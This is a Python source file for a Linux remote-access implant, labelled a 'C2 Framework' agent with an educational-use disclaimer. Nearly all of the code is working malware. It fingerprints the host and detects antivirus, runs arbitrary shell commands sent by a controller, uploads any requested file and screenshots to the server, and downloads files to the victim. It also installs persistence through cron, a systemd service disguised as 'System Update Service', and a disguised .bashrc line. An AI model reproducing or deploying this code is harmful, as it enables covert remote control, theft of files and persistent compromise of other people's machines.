#!/usr/bin/env python3
"""
C2 Framework - Linux Agent
Educational Purpose Only - Unauthorized use is prohibited
"""

import os
import sys
import json
import time
import uuid
import socket
import getpass
import platform
import subprocess
import threading
import base64
import hashlib
import struct
import shutil
from datetime import datetime
from pathlib import Path

try:
    import requests
    import psutil
except ImportError:
    subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'requests', 'psutil', '-q'])
    import requests
    import psutil

# Suppress SSL warnings for self-signed certs
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ═══ Configuration ═══
SERVER_IP = '{{SERVER_IP}}'
SERVER_PORT = {{SERVER_PORT}}
PROTOCOL = '{{PROTOCOL}}'
PERSISTENCE_ENABLED = {{PERSISTENCE}}
PERSISTENCE_METHODS = {{PERSISTENCE_METHODS}}
AUTO_RECONNECT = {{AUTO_RECONNECT}}
ENCRYPTION_ENABLED = {{ENCRYPTION}}
RECONNECT_INTERVAL = {{RECONNECT_INTERVAL}}

SERVER_URL = f'{PROTOCOL}://{SERVER_IP}:{SERVER_PORT}'
AGENT_ID_FILE = os.path.expanduser('~/.cache/.sys_id')


class LinuxAgent:
    def __init__(self):
        self.agent_id = self._get_or_create_id()
        self.running = False
        self.session = requests.Session()
        self.session.verify = False
        self.interval = RECONNECT_INTERVAL
        self.max_backoff = 300
        self.current_backoff = RECONNECT_INTERVAL

    def _get_or_create_id(self):
        try:
            os.makedirs(os.path.dirname(AGENT_ID_FILE), exist_ok=True)
            if os.path.exists(AGENT_ID_FILE):
                with open(AGENT_ID_FILE, 'r') as f:
                    return f.read().strip()
        except Exception:
            pass
        agent_id = str(uuid.uuid4())
        try:
            with open(AGENT_ID_FILE, 'w') as f:
                f.write(agent_id)
        except Exception:
            pass
        return agent_id

    def _headers(self):
        return {'X-Agent-ID': self.agent_id, 'Content-Type': 'application/json'}

    # ─── System Info ───
    def get_system_info(self):
        info = {
            'hostname': socket.gethostname(),
            'username': getpass.getuser(),
            'os': platform.system(),
            'os_version': platform.version(),
            'architecture': platform.machine(),
            'ip_internal': self._get_internal_ip(),
            'mac_address': self._get_mac(),
            'cpu': platform.processor() or self._get_cpu_model(),
            'ram_total': psutil.virtual_memory().total,
            'disk_info': self._get_disk_info(),
            'privileges': 'root' if os.geteuid() == 0 else 'user',
            'screen_resolution': self._get_screen_res(),
            'network_interfaces': self._get_network_interfaces(),
            'dns_servers': self._get_dns_servers(),
            'gpu_info': self._get_gpu_info(),
            'antivirus': self._detect_av(),
        }
        return info

    def get_heartbeat_info(self):
        return {
            'timestamp': int(time.time()),
            'status': 'active',
            'cpu_usage': psutil.cpu_percent(interval=0.5),
            'ram_usage': psutil.virtual_memory().used,
            'active_processes': len(psutil.pids()),
            'running_processes': self._get_running_processes(),
        }

    def _get_internal_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(('8.8.8.8', 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:
            return '127.0.0.1'

    def _get_mac(self):
        try:
            for iface in psutil.net_if_addrs():
                for addr in psutil.net_if_addrs()[iface]:
                    if addr.family == psutil.AF_LINK and addr.address != '00:00:00:00:00:00':
                        return addr.address
        except Exception:
            pass
        return 'unknown'

    def _get_cpu_model(self):
        try:
            with open('/proc/cpuinfo', 'r') as f:
                for line in f:
                    if 'model name' in line:
                        return line.split(':')[1].strip()
        except Exception:
            pass
        return platform.processor() or 'unknown'

    def _get_disk_info(self):
        disks = []
        try:
            for part in psutil.disk_partitions():
                try:
                    usage = psutil.disk_usage(part.mountpoint)
                    disks.append({
                        'device': part.device,
                        'mountpoint': part.mountpoint,
                        'fstype': part.fstype,
                        'total': usage.total,
                        'used': usage.used,
                        'free': usage.free,
                        'percent': usage.percent
                    })
                except Exception:
                    pass
        except Exception:
            pass
        return disks

    def _get_screen_res(self):
        try:
            result = subprocess.run(['xrandr', '--current'], capture_output=True, text=True, timeout=5)
            for line in result.stdout.split('\n'):
                if '*' in line:
                    return line.strip().split()[0]
        except Exception:
            pass
        return 'N/A'

    def _get_network_interfaces(self):
        interfaces = []
        try:
            for iface, addrs in psutil.net_if_addrs().items():
                iface_info = {'name': iface, 'addresses': []}
                for addr in addrs:
                    iface_info['addresses'].append({
                        'family': str(addr.family),
                        'address': addr.address,
                        'netmask': addr.netmask
                    })
                interfaces.append(iface_info)
        except Exception:
            pass
        return interfaces

    def _get_dns_servers(self):
        try:
            with open('/etc/resolv.conf', 'r') as f:
                return [line.split()[1] for line in f if line.startswith('nameserver')]
        except Exception:
            return []

    def _get_gpu_info(self):
        try:
            result = subprocess.run(['lspci'], capture_output=True, text=True, timeout=5)
            for line in result.stdout.split('\n'):
                if 'VGA' in line or 'Display' in line or '3D' in line:
                    return line.strip()
        except Exception:
            pass
        return 'N/A'

    def _detect_av(self):
        av_list = []
        checks = {
            'ClamAV': ['clamav', 'clamd'],
            'ESET': ['esets_daemon'],
            'Sophos': ['savd', 'savscand'],
            'Comodo': ['cmdavd'],
        }
        try:
            for name, procs in checks.items():
                for proc in psutil.process_iter(['name']):
                    if proc.info['name'] and proc.info['name'].lower() in procs:
                        av_list.append(name)
                        break
        except Exception:
            pass
        return ', '.join(av_list) if av_list else 'None detected'

    def _get_running_processes(self):
        procs = []
        try:
            for proc in list(psutil.process_iter(['pid', 'name', 'username', 'cpu_percent', 'memory_percent']))[:50]:
                try:
                    procs.append({
                        'pid': proc.info['pid'],
                        'name': proc.info['name'],
                        'user': proc.info['username'],
                        'cpu': proc.info['cpu_percent'],
                        'mem': round(proc.info['memory_percent'] or 0, 1)
                    })
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    pass
        except Exception:
            pass
        return procs

    # ─── Command Execution ───
    def execute_command(self, command):
        handlers = {
            'shell': self._exec_shell,
            'download': self._exec_download,
            'upload': self._exec_upload,
            'screenshot': self._exec_screenshot,
            'browse': self._exec_browse,
        }
        cmd_type = command.get('type', '')
        cmd_data = command.get('data', '')
        handler = handlers.get(cmd_type)
        if handler:
            return handler(cmd_data, command.get('id', ''))
        return {'output': f'Unknown command type: {cmd_type}', 'exit_code': 1}

    def _exec_shell(self, command_str, cmd_id=''):
        try:
            result = subprocess.run(
                command_str, shell=True, capture_output=True, text=True, timeout=60
            )
            output = result.stdout
            if result.stderr:
                output += result.stderr
            return {'output': output, 'exit_code': result.returncode, 'execution_time': 0}
        except subprocess.TimeoutExpired:
            return {'output': 'Command timed out (60s)', 'exit_code': -1}
        except Exception as e:
            return {'output': str(e), 'exit_code': -1}

    def _exec_browse(self, path, cmd_id=''):
        try:
            path = path or '/'
            items = []
            for entry in sorted(os.scandir(path), key=lambda e: (not e.is_dir(), e.name)):
                try:
                    stat = entry.stat(follow_symlinks=False)
                    items.append({
                        'name': entry.name,
                        'type': 'dir' if entry.is_dir() else 'file',
                        'size': stat.st_size if not entry.is_dir() else 0,
                        'modified': datetime.fromtimestamp(stat.st_mtime).strftime('%Y-%m-%d %H:%M'),
                        'permissions': oct(stat.st_mode)[-3:]
                    })
                except (PermissionError, OSError):
                    items.append({'name': entry.name, 'type': 'unknown', 'size': 0, 'modified': '-', 'permissions': '---'})
            return {'output': json.dumps(items), 'exit_code': 0}
        except Exception as e:
            return {'output': str(e), 'exit_code': 1}

    def _exec_download(self, filepath, cmd_id=''):
        """Upload a file FROM the agent TO the server"""
        try:
            filepath = filepath.strip()
            if not os.path.exists(filepath):
                return {'output': f'File not found: {filepath}', 'exit_code': 1}

            with open(filepath, 'rb') as f:
                file_data = f.read()

            resp = self.session.post(
                f'{SERVER_URL}/api/v1/agent/upload',
                headers={
                    'X-Agent-ID': self.agent_id,
                    'X-File-Path': base64.b64encode(filepath.encode()).decode(),
                    'X-Command-ID': cmd_id
                },
                data=file_data,
                timeout=120
            )

            if resp.status_code == 200:
                return {'output': f'File uploaded: {filepath} ({len(file_data)} bytes)', 'exit_code': 0}
            return {'output': f'Upload failed: {resp.status_code}', 'exit_code': 1}
        except Exception as e:
            return {'output': str(e), 'exit_code': 1}

    def _exec_upload(self, data_str, cmd_id=''):
        """Download a file FROM the server TO the agent"""
        try:
            data = json.loads(data_str) if isinstance(data_str, str) else data_str
            url = f"{SERVER_URL}{data['url']}"
            dest = data.get('dest_path', f"/tmp/{data.get('filename', 'file')}")

            resp = self.session.get(url, timeout=120)
            if resp.status_code == 200:
                os.makedirs(os.path.dirname(dest) or '/tmp', exist_ok=True)
                with open(dest, 'wb') as f:
                    f.write(resp.content)
                return {'output': f'File saved to {dest} ({len(resp.content)} bytes)', 'exit_code': 0}
            return {'output': f'Download failed: {resp.status_code}', 'exit_code': 1}
        except Exception as e:
            return {'output': str(e), 'exit_code': 1}

    def _exec_screenshot(self, data, cmd_id=''):
        try:
            screenshot_path = f'/tmp/.screenshot_{int(time.time())}.png'

            # Try multiple screenshot methods
            methods = [
                ['scrot', '-z', screenshot_path],
                ['import', '-window', 'root', screenshot_path],
                ['gnome-screenshot', '-f', screenshot_path],
                ['xfce4-screenshooter', '-f', '-s', screenshot_path],
            ]

            taken = False
            for method in methods:
                try:
                    result = subprocess.run(method, capture_output=True, timeout=10)
                    if result.returncode == 0 and os.path.exists(screenshot_path):
                        taken = True
                        break
                except (FileNotFoundError, subprocess.TimeoutExpired):
                    continue

            if not taken:
                # Fallback: try Python PIL
                try:
                    from PIL import ImageGrab
                    img = ImageGrab.grab()
                    img.save(screenshot_path)
                    taken = True
                except Exception:
                    pass

            if not taken:
                return {'output': 'No screenshot tool available (install scrot: sudo apt install scrot)', 'exit_code': 1}

            with open(screenshot_path, 'rb') as f:
                img_data = f.read()

            resp = self.session.post(
                f'{SERVER_URL}/api/v1/agent/screenshot',
                headers={
                    'X-Agent-ID': self.agent_id,
                    'X-Command-ID': cmd_id
                },
                data=img_data,
                timeout=30
            )

            os.remove(screenshot_path)

            if resp.status_code == 200:
                return {'output': f'Screenshot taken and uploaded ({len(img_data)} bytes)', 'exit_code': 0}
            return {'output': f'Screenshot upload failed: {resp.status_code}', 'exit_code': 1}
        except Exception as e:
            return {'output': str(e), 'exit_code': 1}

    # ─── Persistence ───
    def install_persistence(self):
        if not PERSISTENCE_ENABLED:
            return

        agent_path = os.path.abspath(sys.argv[0])

        for method in PERSISTENCE_METHODS:
            try:
                if method == 'cron':
                    self._persist_cron(agent_path)
                elif method == 'systemd':
                    self._persist_systemd(agent_path)
                elif method == 'bashrc':
                    self._persist_bashrc(agent_path)
            except Exception:
                pass

    def _persist_cron(self, agent_path):
        try:
            cron_line = f'@reboot {sys.executable} {agent_path} &\n'
            result = subprocess.run(['crontab', '-l'], capture_output=True, text=True)
            current = result.stdout if result.returncode == 0 else ''
            if agent_path not in current:
                new_cron = current.rstrip('\n') + '\n' + cron_line
                proc = subprocess.Popen(['crontab', '-'], stdin=subprocess.PIPE, text=True)
                proc.communicate(input=new_cron)
        except Exception:
            pass

    def _persist_systemd(self, agent_path):
        try:
            service_dir = os.path.expanduser('~/.config/systemd/user')
            os.makedirs(service_dir, exist_ok=True)
            service_content = f"""[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart={sys.executable} {agent_path}
Restart=always
RestartSec=10

[Install]
WantedBy=default.target
"""
            service_file = os.path.join(service_dir, 'sys-update.service')
            with open(service_file, 'w') as f:
                f.write(service_content)
            subprocess.run(['systemctl', '--user', 'daemon-reload'], capture_output=True)
            subprocess.run(['systemctl', '--user', 'enable', 'sys-update.service'], capture_output=True)
        except Exception:
            pass

    def _persist_bashrc(self, agent_path):
        try:
            bashrc = os.path.expanduser('~/.bashrc')
            line = f'\n# System update\nnohup {sys.executable} {agent_path} > /dev/null 2>&1 &\n'
            if os.path.exists(bashrc):
                with open(bashrc, 'r') as f:
                    content = f.read()
                if agent_path not in content:
                    with open(bashrc, 'a') as f:
                        f.write(line)
        except Exception:
            pass

    # ─── Communication ───
    def register(self):
        try:
            info = self.get_system_info()
            resp = self.session.post(
                f'{SERVER_URL}/api/v1/agent/register',
                headers=self._headers(),
                json=info,
                timeout=15
            )
            if resp.status_code == 200:
                data = resp.json()
                self.interval = data.get('interval', RECONNECT_INTERVAL)
                self.current_backoff = self.interval
                return data.get('commands', [])
        except Exception:
            pass
        return None

    def heartbeat(self):
        try:
            info = self.get_heartbeat_info()
            resp = self.session.post(
                f'{SERVER_URL}/api/v1/agent/heartbeat',
                headers=self._headers(),
                json=info,
                timeout=15
            )
            if resp.status_code == 200:
                data = resp.json()
                self.current_backoff = self.interval
                return data.get('commands', [])
            elif resp.status_code == 404:
                # Re-register
                return self.register()
        except Exception:
            pass
        return None

    def send_result(self, command_id, result):
        try:
            self.session.post(
                f'{SERVER_URL}/api/v1/agent/result',
                headers=self._headers(),
                json={
                    'command_id': command_id,
                    'output': result.get('output', ''),
                    'exit_code': result.get('exit_code', 0),
                    'execution_time': result.get('execution_time', 0)
                },
                timeout=15
            )
        except Exception:
            pass

    # ─── Main Loop ───
    def start(self):
        self.running = True

        # Install persistence
        self.install_persistence()

        # Register
        commands = self.register()
        if commands is None:
            pass  # Will retry in the loop
        elif commands:
            for cmd in commands:
                result = self.execute_command(cmd)
                self.send_result(cmd['id'], result)

        # Main loop
        while self.running:
            try:
                commands = self.heartbeat()
                if commands:
                    for cmd in commands:
                        result = self.execute_command(cmd)
                        self.send_result(cmd['id'], result)
                    self.current_backoff = self.interval
                elif commands is None and AUTO_RECONNECT:
                    # Connection failed, exponential backoff
                    self.current_backoff = min(self.current_backoff * 2, self.max_backoff)

                time.sleep(self.current_backoff)
            except KeyboardInterrupt:
                self.running = False
                break
            except Exception:
                time.sleep(self.current_backoff)
                if AUTO_RECONNECT:
                    self.current_backoff = min(self.current_backoff * 2, self.max_backoff)


def main():
    agent = LinuxAgent()
    agent.start()


if __name__ == '__main__':
    main()
